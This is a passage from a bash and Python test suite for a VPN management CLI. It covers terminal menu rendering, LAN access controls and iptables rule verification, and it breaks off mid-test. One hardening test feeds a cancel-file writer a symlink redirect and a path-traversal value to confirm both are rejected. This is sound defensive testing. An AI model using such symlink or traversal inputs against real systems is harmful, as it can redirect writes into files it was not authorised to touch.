# Part 1: Full menu -> option 8 (-lan) -> picker -> Enter cancel -> verify clean redraw, 1 blank line after header/before prompt, and 9)/10) alignment
m_fd, s_fd = pty.openpty()
fcntl.ioctl(s_fd, termios.TIOCSWINSZ, struct.pack("HHHH", 30, 100, 0, 0))
proc = subprocess.Popen([piawg], stdin=s_fd, stdout=s_fd, stderr=s_fd, env=env, close_fds=True, start_new_session=True)
os.close(s_fd)
buf = b""
try:
    buf = read_until(m_fd, proc, b"Select action (1-18, or 'exit' to quit): ", buf)

    # Enter option 8 (-lan) from main menu: must NOT emit nested 1049h or 1049l
    buf = b""
    os.write(m_fd, b"8\n")
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)
    assert b"\x1b[?1049h" not in buf and b"\x1b[?1049l" not in buf, f"-lan inside main menu emitted nested alt-screen seqs:\n{buf!r}"
    assert b"\x1b[H\x1b[2J" in buf, f"-lan menu did not redraw screen:\n{buf!r}"
    lan_lines = strip_ansi(buf.decode("utf-8", "replace")).split("\n")
    # Verify exact 1 blank line between summary block (Global Allow: -> Clients (12):) and '  1) Show all clients'
    idx_glob = next(i for i, l in enumerate(lan_lines) if l.startswith("Global Allow:   "))
    assert lan_lines[idx_glob + 1].startswith("Clients (12):   ") and lan_lines[idx_glob + 2] == "" and lan_lines[idx_glob + 3].startswith("  1) Show all clients"), \
        f"Expected Clients (12): and 1 blank line after Global Allow: in summary block:\n{lan_lines[idx_glob:idx_glob+5]!r}"
    # Verify exact 1 blank line between '  7) Toggle default policy' and 'Select action'
    idx_7 = next(i for i, l in enumerate(lan_lines) if "7) Toggle default policy" in l)
    assert lan_lines[idx_7 + 1] == "" and lan_lines[idx_7 + 2].startswith("Select action (1-7"), \
        f"Expected exactly 1 blank line before Select action prompt:\n{lan_lines[idx_7:idx_7+4]!r}"

    # Open client picker (option 4 -> includes 0) All clients (global) + 12 clients)
    buf = b""
    os.write(m_fd, b"4\n")
    buf = read_until(m_fd, proc, b"Select client to add allowed LAN target(s) (Enter to return): ", buf)
    assert b"\x1b[H\x1b[2J" in buf, f"Client picker did not redraw screen:\n{buf!r}"
    pick_lines = strip_ansi(buf.decode("utf-8", "replace")).split("\n")
    idx_hdr = next(i for i, l in enumerate(pick_lines) if l == "::: Allow Specific LAN Target :::")
    assert pick_lines[idx_hdr + 1] == "" and pick_lines[idx_hdr + 2] == "  0) All clients (global)", \
        f"Expected exactly 1 blank line after picker header and right-aligned 0):\n{pick_lines[idx_hdr:idx_hdr+4]!r}"
    line_9 = next(l for l in pick_lines if "9) dev09" in l)
    line_10 = next(l for l in pick_lines if "10) dev10" in l)
    assert line_9.startswith("  9) dev09") and line_10.startswith(" 10) dev10"), \
        f"Expected right-aligned 9)/10) in client picker: {line_9!r} vs {line_10!r}"
    assert line_9.index(")") == line_10.index(")"), \
        f"')' not vertically aligned: {line_9!r} vs {line_10!r}"
    idx_12 = next(i for i, l in enumerate(pick_lines) if "12) dev12" in l)
    assert pick_lines[idx_12 + 1] == "" and pick_lines[idx_12 + 2].startswith("Select client to add allowed LAN target(s)"), \
        f"Expected exactly 1 blank line between last client and Select prompt:\n{pick_lines[idx_12:idx_12+4]!r}"

    # Press bare Enter to cancel picker -> must immediately redraw -lan menu without ::: Cancelled., pause, or lingering picker items
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)
    assert b"\x1b[H\x1b[2J" in buf, f"Cancel did not redraw -lan menu:\n{buf!r}"
    cancel_txt = strip_ansi(buf.decode("utf-8", "replace"))
    assert "::: Cancelled." not in cancel_txt, f"Cancel leaked ::: Cancelled.:\n{cancel_txt}"
    assert "Press Enter to continue..." not in cancel_txt, f"Cancel paused unexpectedly:\n{cancel_txt}"
    assert "dev12" not in cancel_txt, f"Lingering picker output stacked above -lan menu:\n{cancel_txt}"

    # Exit -lan back to main menu -> must NOT emit 1049l
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-18, or 'exit' to quit): ", buf)
    assert b"\x1b[?1049l" not in buf, f"Exiting -lan back to main menu prematurely emitted 1049l:\n{buf!r}"

    # Check option 4 (-s / prompt_select_clients) spacing & 9)/10) alignment
    buf = b""
    os.write(m_fd, b"4\n")
    buf = read_until(m_fd, proc, b"Enter index/name of the client(s) to show (Enter to cancel): ", buf)
    s_lines = strip_ansi(buf.decode("utf-8", "replace")).split("\n")
    s_hdr = next(i for i, l in enumerate(s_lines) if l == "::: Available client profiles :::")
    assert s_lines[s_hdr + 1] == "" and s_lines[s_hdr + 2].startswith("  1) dev01"), \
        f"prompt_select_clients missing 1 blank line after header:\n{s_lines[s_hdr:s_hdr+4]!r}"
    s9 = next(l for l in s_lines if "9) dev09" in l)
    s10 = next(l for l in s_lines if "10) dev10" in l)
    assert s9.startswith("  9) dev09") and s10.startswith(" 10) dev10") and s9.index(")") == s10.index(")"), \
        f"prompt_select_clients misaligned 9)/10): {s9!r} vs {s10!r}"
    s12 = next(i for i, l in enumerate(s_lines) if "12) dev12" in l)
    assert s_lines[s12 + 1] == "" and s_lines[s12 + 2].startswith("Enter index/name of the client(s)"), \
        f"prompt_select_clients missing 1 blank line before prompt:\n{s_lines[s12:s12+4]!r}"

    # Cancel -s -> clean return to main menu
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-18, or 'exit' to quit): ", buf)
    assert "::: Cancelled." not in strip_ansi(buf.decode("utf-8", "replace"))

    # Exit main menu
    os.write(m_fd, b"exit\n")
    assert proc.wait(timeout=5) == 0
finally:
    if proc.poll() is None:
        proc.kill()
        proc.wait(timeout=2)
    os.close(m_fd)

# Part 2: Tall output in -lan (option 1 Show all clients in 8-row PTY) routes through built-in zero-flicker pager and returns directly to -lan menu on Enter
m_fd, s_fd = pty.openpty()
fcntl.ioctl(s_fd, termios.TIOCSWINSZ, struct.pack("HHHH", 8, 100, 0, 0))
proc = subprocess.Popen([piawg, "-lan"], stdin=s_fd, stdout=s_fd, stderr=s_fd, env=env, close_fds=True, start_new_session=True)
os.close(s_fd)
buf = b""
try:
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)
    buf = b""
    os.write(m_fd, b"1\n")
    buf = read_until(m_fd, proc, b"Up/Down Scroll | Press Enter to return to menu", buf)
    assert b"\x1b[?1049l" not in buf, f"Sub-menu pager emitted premature 1049l:\n{buf!r}"
    # Press Enter in pager -> returns directly to freshly redrawn -lan menu without Press Enter to continue...
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)
    assert b"\x1b[H\x1b[2J" in buf, f"Returning from sub-menu pager did not redraw -lan menu:\n{buf!r}"
    assert b"Press Enter to continue..." not in buf, f"Returning from sub-menu pager should not double-pause:\n{buf!r}"
    os.write(m_fd, b"\n")
    assert proc.wait(timeout=5) == 0
finally:
    if proc.poll() is None:
        proc.kill()
        proc.wait(timeout=2)
    os.close(m_fd)
PY
pass "[UI/Menu] Redraw sub-menus in alt-screen with tall-output pager, unified spacing, and 10+ index alignment"

# 44h. Continuous in-place -lan loops (-full, -reset, -allow, -deny), short-terminal fallback & _mark_menu_cancelled on [y/N] decline
LAN_LOOP_DIR="$TMP_ROOT/lan_loop_test"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$LAN_LOOP_DIR" PIAWG_HOST="vpn.example.com" PIAWG_PORT="443" PIAWG_DNS1="1.1.1.1" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
for cname in alpha beta gamma delta epsilon; do
  PIAWG_DIR="$LAN_LOOP_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=1 REAL_AWG="$MOCK_AWG" "$PIAWG_BIN" -a -n "$cname" -y >/dev/null
done

python3 - "$PIAWG_BIN" "$LAN_LOOP_DIR" "$MOCK_AWG" << 'PY' || fail "44h: continuous -lan loops & short-terminal fallback PTY test failed"
import fcntl, os, pty, re, select, struct, subprocess, sys, termios, time

piawg, loop_dir, mock_awg = sys.argv[1:4]
env = os.environ.copy()
env.update({
    "NO_COLOR": "1",
    "TERM": "xterm-256color",
    "PIAWG_DIR": loop_dir,
    "PIAWG_NO_SUDO": "1",
    "PIAWG_SKIP_SYNC": "1",
    "REAL_AWG": mock_awg,
})
env.pop("PIAWG_NO_ALT_SCREEN", None)

def read_until(fd, proc, needle, buf=b"", timeout=6.0):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if needle in buf:
            return buf
        r, _, _ = select.select([fd], [], [], 0.1)
        if r:
            try:
                chunk = os.read(fd, 4096)
            except OSError:
                break
            if not chunk:
                break
            buf += chunk
        elif proc.poll() is not None:
            break
    raise AssertionError(f"Timed out waiting for {needle!r}; got:\n{buf.decode('utf-8', 'replace')}")

def strip_ansi(s):
    return re.sub(r"\x1b\[[0-9;?]*[ -/]*[@-~]", "", s).replace("\r\n", "\n").replace("\r", "")

# Part 1: Continuous in-place -full, -reset, -allow, -deny loops with live LAN status updates & inline __FULL__/0-target feedback
m_fd, s_fd = pty.openpty()
fcntl.ioctl(s_fd, termios.TIOCSWINSZ, struct.pack("HHHH", 32, 100, 0, 0))
proc = subprocess.Popen([piawg, "-lan"], stdin=s_fd, stdout=s_fd, stderr=s_fd, env=env, close_fds=True, start_new_session=True)
os.close(s_fd)
buf = b""
try:
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)

    # Option 3 (-full): grant alpha & beta in place, verify status updates immediately from LAN: None -> LAN: Full
    buf = b""
    os.write(m_fd, b"3\n")
    buf = read_until(m_fd, proc, b"Select client for full LAN access (Enter to return): ", buf)
    t = strip_ansi(buf.decode("utf-8", "replace"))
    assert "1) alpha" in t and "LAN: None" in t, f"Option 3 missing LAN: None status:\n{t}"
    buf = b""
    os.write(m_fd, b"1\n")
    buf = read_until(m_fd, proc, b"Select client for full LAN access (Enter to return): ", buf)
    t = strip_ansi(buf.decode("utf-8", "replace"))
    assert "Press Enter to continue..." not in t, f"Option 3 paused unexpectedly:\n{t}"
    assert "─" in t and "alpha" in t and "LAN: Full" in t, f"Option 3 did not refresh alpha to LAN: Full inline:\n{t}"
    buf = b""
    os.write(m_fd, b"2\n")
    buf = read_until(m_fd, proc, b"Select client for full LAN access (Enter to return): ", buf)
    t = strip_ansi(buf.decode("utf-8", "replace"))
    assert t.count("LAN: Full") >= 2, f"Option 3 did not refresh beta to LAN: Full inline:\n{t}"
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)
    assert "Clients (5):    2 Full | 0 Limited | 3 None" in strip_ansi(buf.decode("utf-8", "replace"))

    # Option 6 (-reset): reset beta in place -> refreshes immediately to LAN: None
    buf = b""
    os.write(m_fd, b"6\n")
    buf = read_until(m_fd, proc, b"Select client to reset to None (WAN-only) (Enter to return): ", buf)
    buf = b""
    os.write(m_fd, b"2\n")
    buf = read_until(m_fd, proc, b"Select client to reset to None (WAN-only) (Enter to return): ", buf)
    t = strip_ansi(buf.decode("utf-8", "replace"))
    assert "Press Enter to continue..." not in t, f"Option 6 paused unexpectedly:\n{t}"
    beta_line = next(l for l in t.splitlines() if "2) beta" in l)
    assert "LAN: None" in beta_line, f"Option 6 did not refresh beta to LAN: None:\n{t}"
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)

    # Option 4 (-allow): add target to beta inline -> refreshes to LAN: Limited (1) -> re-pick beta shows existing target -> Enter cancels Step 2 cleanly
    buf = b""
    os.write(m_fd, b"4\n")
    buf = read_until(m_fd, proc, b"Select client to add allowed LAN target(s) (Enter to return): ", buf)
    buf = b""
    os.write(m_fd, b"2\n")
    buf = read_until(m_fd, proc, b"Enter to cancel): ", buf)
    t = strip_ansi(buf.decode("utf-8", "replace"))
    assert "─" in t and "Current allowed targets: None" in t and "2) beta" in t, f"Option 4 Step 2 did not render inline:\n{t}"
    buf = b""
    os.write(m_fd, b"192.168.1.50:8096/tcp\n")
    buf = read_until(m_fd, proc, b"Select client to add allowed LAN target(s) (Enter to return): ", buf)
    t = strip_ansi(buf.decode("utf-8", "replace"))
    beta_line = next(l for l in t.splitlines() if "2) beta" in l)
    assert "LAN: Limited (1)" in beta_line and "Press Enter to continue..." not in t, f"Option 4 did not update beta to LAN: Limited (1) inline:\n{t}"
    buf = b""
    os.write(m_fd, b"2\n")
    buf = read_until(m_fd, proc, b"Enter to cancel): ", buf)
    t = strip_ansi(buf.decode("utf-8", "replace"))
    assert "1) 192.168.1.50:8096/tcp" in t, f"Option 4 Step 2 did not list existing target:\n{t}"
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select client to add allowed LAN target(s) (Enter to return): ", buf)
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)

    # Option 5 (-deny): __FULL__ feedback inline, 0-target feedback inline, then remove beta's target inline -> refreshes to WAN-only
    buf = b""
    os.write(m_fd, b"5\n")
    buf = read_until(m_fd, proc, b"Select client to remove LAN target(s) (Enter to return): ", buf)
    # 1) alpha has full LAN -> inline error, stays in picker without pause
    buf = b""
    os.write(m_fd, b"1\n")
    buf = read_until(m_fd, proc, b"Select client to remove LAN target(s) (Enter to return): ", buf)
    t = strip_ansi(buf.decode("utf-8", "replace"))
    assert "alpha currently has full LAN access" in t and "Press Enter to continue..." not in t, f"Option 5 __FULL__ feedback not inline:\n{t}"
    # 3) gamma has 0 targets -> inline feedback, stays in picker without pause
    buf = b""
    os.write(m_fd, b"3\n")
    buf = read_until(m_fd, proc, b"Select client to remove LAN target(s) (Enter to return): ", buf)
    t = strip_ansi(buf.decode("utf-8", "replace"))
    assert "gamma has no whitelisted LAN targets" in t and "Press Enter to continue..." not in t, f"Option 5 0-target feedback not inline:\n{t}"
    # 2) beta has 1 target -> inline Step 2 -> remove 1 -> refreshes to WAN-only
    buf = b""
    os.write(m_fd, b"2\n")
    buf = read_until(m_fd, proc, b"Enter target number(s) or value(s) to remove (Enter to cancel): ", buf)
    t = strip_ansi(buf.decode("utf-8", "replace"))
    assert "─" in t and "1) 192.168.1.50:8096/tcp" in t and "2) beta" in t, f"Option 5 Step 2 did not render inline:\n{t}"
    buf = b""
    os.write(m_fd, b"1\n")
    buf = read_until(m_fd, proc, b"Select client to remove LAN target(s) (Enter to return): ", buf)
    t = strip_ansi(buf.decode("utf-8", "replace"))
    beta_line = next(l for l in t.splitlines() if "2) beta" in l)
    assert "LAN: None" in beta_line and "Press Enter to continue..." not in t, f"Option 5 did not refresh beta to LAN: None:\n{t}"
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)
    os.write(m_fd, b"\n")
    assert proc.wait(timeout=5) == 0
finally:
    if proc.poll() is None:
        proc.kill()
        proc.wait(timeout=2)
    os.close(m_fd)

# Part 2: Short-terminal standalone fallback in -lan loop (9 rows -> standalone parameterized title + pause; 5 rows -> pager returning to client list)
m_fd, s_fd = pty.openpty()
fcntl.ioctl(s_fd, termios.TIOCSWINSZ, struct.pack("HHHH", 9, 80, 0, 0))
proc = subprocess.Popen([piawg, "-lan"], stdin=s_fd, stdout=s_fd, stderr=s_fd, env=env, close_fds=True, start_new_session=True)
os.close(s_fd)
buf = b""
try:
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)
    buf = b""
    os.write(m_fd, b"3\n")
    buf = read_until(m_fd, proc, b"Select client for full LAN access (Enter to return): ", buf)
    buf = b""
    os.write(m_fd, b"2\n")
    buf = read_until(m_fd, proc, b"Press Enter to return to client list...", buf)
    t = strip_ansi(buf.decode("utf-8", "replace"))
    assert "::: Grant Full LAN Access :::" in t and "::: Client Details :::" not in t, f"Standalone fallback used wrong title:\n{t}"
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select client for full LAN access (Enter to return): ", buf)
    t = strip_ansi(buf.decode("utf-8", "replace"))
    beta_line = next(l for l in t.splitlines() if "2) beta" in l)
    assert "LAN: Full" in beta_line, f"Short-terminal fallback did not refresh list on return:\n{t}"
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)
    os.write(m_fd, b"\n")
    assert proc.wait(timeout=5) == 0
finally:
    if proc.poll() is None:
        proc.kill()
        proc.wait(timeout=2)
    os.close(m_fd)

# Ultra-short 5-row PTY: Option 2 (inspect) routes through pager and returns directly to client list
m_fd, s_fd = pty.openpty()
fcntl.ioctl(s_fd, termios.TIOCSWINSZ, struct.pack("HHHH", 5, 80, 0, 0))
proc = subprocess.Popen([piawg, "-lan"], stdin=s_fd, stdout=s_fd, stderr=s_fd, env=env, close_fds=True, start_new_session=True)
os.close(s_fd)
buf = b""
try:
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)
    buf = b""
    os.write(m_fd, b"2\n")
    buf = read_until(m_fd, proc, b"Select client to inspect (Enter to return): ", buf)
    buf = b""
    os.write(m_fd, b"1\n")
    buf = read_until(m_fd, proc, b"Up/Down Scroll | Press Enter to return to menu", buf)
    buf = b""
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select client to inspect (Enter to return): ", buf)
    assert b"Press Enter to return to client list..." not in buf, f"Inspect pager double-paused:\n{buf!r}"
    os.write(m_fd, b"\n")
    buf = read_until(m_fd, proc, b"Select action (1-7, Enter to exit): ", buf)
    os.write(m_fd, b"\n")
    assert proc.wait(timeout=5) == 0
finally:
    if proc.poll() is None:
        proc.kill()
        proc.wait(timeout=2)
    os.close(m_fd)

# Part 3: Main menu -> option 16 (-obfs) -> decline [y/N]: skips redundant Press Enter pause
m_fd, s_fd = pty.openpty()
fcntl.ioctl(s_fd, termios.TIOCSWINSZ, struct.pack("HHHH", 30, 100, 0, 0))
proc = subprocess.Popen([piawg], stdin=s_fd, stdout=s_fd, stderr=s_fd, env=env, close_fds=True, start_new_session=True)
os.close(s_fd)
buf = b""
try:
    buf = read_until(m_fd, proc, b"Select action (1-18, or 'exit' to quit): ", buf)
    buf = b""
    os.write(m_fd, b"16\n")
    buf = read_until(m_fd, proc, b"Select option (1-3, Enter to cancel): ", buf)
    buf = b""
    os.write(m_fd, b"2\n")
    buf = read_until(m_fd, proc, b"[y/N]: ", buf)
    buf = b""
    os.write(m_fd, b"n\n")
    buf = read_until(m_fd, proc, b"Select action (1-18, or 'exit' to quit): ", buf)
    assert b"Press Enter to return to menu..." not in buf, f"Declining -obfs [y/N]: should skip menu pause:\n{buf!r}"
    os.write(m_fd, b"exit\n")
    assert proc.wait(timeout=5) == 0
finally:
    if proc.poll() is None:
        proc.kill()
        proc.wait(timeout=2)
    os.close(m_fd)
PY
pass "[UI/LAN] Run continuous in-place -lan loops, short-terminal fallback, and -obfs [y/N] cancel pause skip"

# 44i. Root-mode _PIAWG_MENU_CANCEL_FILE purge immunity & _mark_menu_cancelled hardening
! grep -qE '(^|[^_])PIAWG_MENU_CANCEL_FILE' "$PIAWG_BIN" || fail "44i: unprefixed PIAWG_MENU_CANCEL_FILE still present in bin/piawg"
bash -c '
  set -euo pipefail
  _PIAWG_MENU_CANCEL_FILE="/tmp/piawg-menu-cancel.probe"
  _PIAWG_ALT_SCREEN_INHERITED="1"
  PIAWG_SHOULD_PURGE="1"
  for _v in "${!PIAWG_@}"; do
    unset "$_v"
  done
  [[ "${_PIAWG_MENU_CANCEL_FILE:-}" == "/tmp/piawg-menu-cancel.probe" ]] || exit 11
  [[ "${_PIAWG_ALT_SCREEN_INHERITED:-}" == "1" ]] || exit 12
  [[ -z "${PIAWG_SHOULD_PURGE:-}" ]] || exit 13
' || fail "44i: _PIAWG_MENU_CANCEL_FILE did not survive EUID=0 PIAWG_* purge simulation"

# Verify _mark_menu_cancelled rejects symlinks, non-existent files, and traversal paths while writing to a valid owned sentinel
CANCEL_OK=$(mktemp /tmp/piawg-menu-cancel.XXXXXX)
CANCEL_TARGET=$(mktemp /tmp/piawg-cancel-target.XXXXXX)
CANCEL_SYM="/tmp/piawg-menu-cancel.sym.$$"
ln -sf "$CANCEL_TARGET" "$CANCEL_SYM"
trap 'rm -f "$CANCEL_OK" "$CANCEL_TARGET" "$CANCEL_SYM"' RETURN 2>/dev/null || true
bash -c '
  set -euo pipefail
  eval "$(awk "/^_mark_menu_cancelled\(\) \{/,/^\}/" "$1")"
  _PIAWG_MENU_CANCEL_FILE="$2" _mark_menu_cancelled
  [[ -s "$2" ]] || exit 21
  _PIAWG_MENU_CANCEL_FILE="$3" _mark_menu_cancelled
  [[ ! -s "$4" ]] || exit 22
  _PIAWG_MENU_CANCEL_FILE="/tmp/piawg-menu-cancel.nonexistent.$$" _mark_menu_cancelled
  [[ ! -e "/tmp/piawg-menu-cancel.nonexistent.$$" ]] || exit 23
  _PIAWG_MENU_CANCEL_FILE="/tmp/piawg-menu-cancel.../evil" _mark_menu_cancelled
' _ "$PIAWG_BIN" "$CANCEL_OK" "$CANCEL_SYM" "$CANCEL_TARGET" || {
  rm -f "$CANCEL_OK" "$CANCEL_TARGET" "$CANCEL_SYM"
  fail "44i: _mark_menu_cancelled hardening checks failed"
}
rm -f "$CANCEL_OK" "$CANCEL_TARGET" "$CANCEL_SYM"
pass "[UI/Security] Protect _PIAWG_MENU_CANCEL_FILE in root mode and harden _mark_menu_cancelled"

# ==============================================================================
# 45. LAN/Security/Firewall: isolation, import validation, custom iface, IPv6 idempotency, rp_filter & multi-NIC egress
# ==============================================================================

# 45a. [C-1] & [H-2]: PIAWG_LAN_IN_<iface>, multicast/reserved ranges, DNAT companion rules, legacy INPUT hook pruning, drift & teardown
C1_AUDIT_DIR="$TMP_ROOT/audit_c1_h2"
C1_ST4="$TMP_ROOT/audit_c1_ipt4.json"
C1_ST6="$TMP_ROOT/audit_c1_ipt6.json"
C1_BIN="$TMP_ROOT/audit_c1_bin"
mkdir -p "$C1_BIN"
cp "$LAN_BIN/"* "$C1_BIN/"
cat > "$C1_BIN/iptables" << EOF
#!/bin/bash
SCOPE_IPT_STATE="$C1_ST4" exec "$C1_BIN/iptables.impl" "\$@"
EOF
cat > "$C1_BIN/iptables-restore" << EOF
#!/bin/bash
SCOPE_IPT_STATE="$C1_ST4" exec "$C1_BIN/iptables-restore.impl" "\$@"
EOF
cat > "$C1_BIN/ip6tables" << EOF
#!/bin/bash
SCOPE_IPT_STATE="$C1_ST6" exec "$C1_BIN/iptables.impl" "\$@"
EOF
cat > "$C1_BIN/ip6tables-restore" << EOF
#!/bin/bash
SCOPE_IPT_STATE="$C1_ST6" exec "$C1_BIN/iptables-restore.impl" "\$@"
EOF
chmod +x "$C1_BIN/iptables" "$C1_BIN/iptables-restore" "$C1_BIN/ip6tables" "$C1_BIN/ip6tables-restore"

PATH="$V6_BIN:$PATH" PIAWG_PROC_IPV6_DIR="$V6_PROC" PIAWG_ENTRYPOINT_INIT_ONLY=1 \
  PIAWG_TEST_NET_MODE="host" PIAWG_DIR="$C1_AUDIT_DIR" PIAWG_HOST="vpn.example.com" \
  PIAWG_DNS1="192.168.1.53" PIAWG_IPV6_BLOCK="1" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null

# Pre-seed legacy INPUT -> PIAWG_LAN_awg0 hook (simulating upgrade from pre-fix v2.0.0) + DOCKER-USER
python3 - "$C1_ST4" "$C1_ST6" << 'PY'
import json, sys
s4, s6 = sys.argv[1:3]
json.dump({
    "filter": {
        "INPUT": ["-i awg0 -j PIAWG_LAN_awg0"],
        "FORWARD": ["-j DOCKER-USER", "-j DOCKER-FORWARD"],
        "DOCKER-USER": ["-j RETURN"],
        "PIAWG_LAN_awg0": [],
    },
    "nat": {"POSTROUTING": []},
}, open(s4, "w"))
json.dump({
    "filter": {
        "INPUT": ["-i awg0 -j PIAWG_LAN_awg0"],
        "FORWARD": [],
        "PIAWG_LAN_awg0": [],
    }
}, open(s6, "w"))
PY

# Simulate startup: pre-up apply -> PostUp -> post-up apply
PATH="$C1_BIN:$PATH" PIAWG_DIR="$C1_AUDIT_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 "$PIAWG_BIN" --internal-lan-apply
while IFS= read -r _hl; do
  _hc="${_hl#*=}"; _hc="${_hc//%i/awg0}"
  PATH="$C1_BIN:$PATH" bash -c "$_hc"
done < <(grep -E '^PostUp[[:space:]]*=' "$C1_AUDIT_DIR/awg0.conf")
PATH="$C1_BIN:$PATH" PIAWG_DIR="$C1_AUDIT_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 "$PIAWG_BIN" --internal-lan-apply

PATH="$C1_BIN:$PATH" PIAWG_DIR="$C1_AUDIT_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 REAL_AWG="$MOCK_AWG" \
  "$PIAWG_BIN" -a -n wanclient -y >/dev/null
PATH="$C1_BIN:$PATH" PIAWG_DIR="$C1_AUDIT_DIR" PIAWG_NO_SUDO=1 PIAWG_SKIP_SYNC=0 PIAWG_TEST_LAN_FIREWALL=1 REAL_AWG="$MOCK_AWG" \
  "$PIAWG_BIN" -lan -allow wanclient 192.168.1.50:8085/tcp >/dev/null

# Verify C-1 (PIAWG_LAN_IN_awg0 catch-all, multicast/reserved FORWARD blocks, legacy INPUT hook pruned),
# H-2 (--ctorigdst / --ctorigdstport companion rule), and M-2 (-A FORWARD below DOCKER-USER)
python3 - "$C1_ST4" "$C1_ST6" << 'PY' || fail "C-1/H-2/M-2 firewall verification failed"
import json, sys
s4 = json.load(open(sys.argv[1]))
s6 = json.load(open(sys.argv[2]))
f4, f6 = s4["filter"], s6["filter"]

assert f4["INPUT"] == ["-i awg0 -j PIAWG_LAN_IN_awg0"], f"C-1 IPv4 INPUT hook wrong: {f4['INPUT']}"
assert f6["INPUT"] == ["-i awg0 -j PIAWG_LAN_IN_awg0"], f"C-1 IPv6 INPUT hook wrong: {f6['INPUT']}"
assert f4["PIAWG_LAN_IN_awg0"][-2:] == ["-p tcp -j REJECT --reject-with tcp-reset", "-j REJECT"], f4["PIAWG_LAN_IN_awg0"]
assert f6["PIAWG_LAN_IN_awg0"][-2:] == ["-p tcp -j REJECT --reject-with tcp-reset", "-j REJECT"], f6["PIAWG_LAN_IN_awg0"]

for mcast in ("224.0.0.0/4", "240.0.0.0/4"):
    assert f"-p tcp -d {mcast} -j REJECT --reject-with tcp-reset" in f4["PIAWG_LAN_awg0"], f"Missing {mcast} tcp-reset"
    assert f"-d {mcast} -j REJECT --reject-with icmp-admin-prohibited" in f4["PIAWG_LAN_awg0"], f"Missing {mcast} reject"
assert "-p tcp -d ff00::/8 -j REJECT --reject-with tcp-reset" in f6["PIAWG_LAN_awg0"], "Missing ff00::/8 tcp-reset"
assert "-d ff00::/8 -j REJECT --reject-with icmp6-adm-prohibited" in f6["PIAWG_LAN_awg0"], "Missing ff00::/8 reject"

# H-2: companion DNAT rule alongside -d rule
assert "-s 10.8.1.2/32 -d 192.168.1.50/32 -p tcp -m tcp --dport 8085 -j RETURN" in f4["PIAWG_LAN_awg0"]
assert "-s 10.8.1.2/32 -p tcp -m conntrack --ctstate DNAT --ctorigdst 192.168.1.50/32 --ctorigdstport 8085 -j RETURN" in f4["PIAWG_LAN_awg0"]

# M-2: FORWARD ordering -> PIAWG_LAN_awg0 (0), TCPMSS, DOCKER-USER, DOCKER-FORWARD, then ACCEPT rules at bottom
fwd = f4["FORWARD"]
assert fwd[0] == "-i awg0 -j PIAWG_LAN_awg0", f"FORWARD[0] mismatch: {fwd}"
du_idx = fwd.index("-j DOCKER-USER")
acc_in_idx = fwd.index("-i awg0 -j ACCEPT")
acc_rel_idx = fwd.index("-o awg0 -m conntrack --ctstate RELATED,ESTABLISHED -j ACCEPT")
assert du_idx < acc_in_idx and du_idx < acc_rel_idx, f"M-2: ACCEPT rules bypassed DOCKER-USER: {fwd}"
PY

# Verify real-kernel libxt_conntrack /32-omitted & default --reject-with output still passes piawg -d without false drift
python3 - "$C1_ST4" "$C1_ST6" << 'PY'
import json, sys
for p, r_def in ((sys.argv[1], "icmp-port-unreachable"), (sys.argv[2], "icmp6-port-unreachable")):
    st = json.load(open(p))
    st["filter"]["PIAWG_LAN_awg0"] = [r.replace("--ctorigdst 192.168.1.50/32", "--ctorigdst 192.168.1.50") for r in st["filter"]["PIAWG_LAN_awg0"]]
    st["filter"]["PIAWG_LAN_IN_awg0"] = [
        (f"{r} --reject-with {r_def}" if r == "-j REJECT" else r)
        for r in st["filter"]["PIAWG_LAN_IN_awg0"]
    ]
    json.dump(st, open(p, "w"))
PY
cp "$C1_AUDIT_DIR/awg0.conf" "$OBFS_LIVE_CONF"
PATH="$C1_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" PIAWG_DIR="$C1_AUDIT_DIR" REAL_AWG="$C1_BIN/awg" \
  "$PIAWG_BIN" -d >/dev/null || fail "C-1/H-2: piawg -d false drift on kernel-normalized --ctorigdst / --reject-with"

# Corrupting PIAWG_LAN_IN_awg0 (IPv6) must fail both piawg -d AND verify_awg_reload (via piawg -obfs)
"$C1_BIN/ip6tables" -t filter -F PIAWG_LAN_IN_awg0
if PATH="$C1_BIN:$PATH" OBFS_LIVE_CONF="$OBFS_LIVE_CONF" PIAWG_DIR="$C1_AUDIT_DIR" REAL_AWG="$C1_BIN/awg" "$PIAWG_BIN" -d &>/dev/null; then
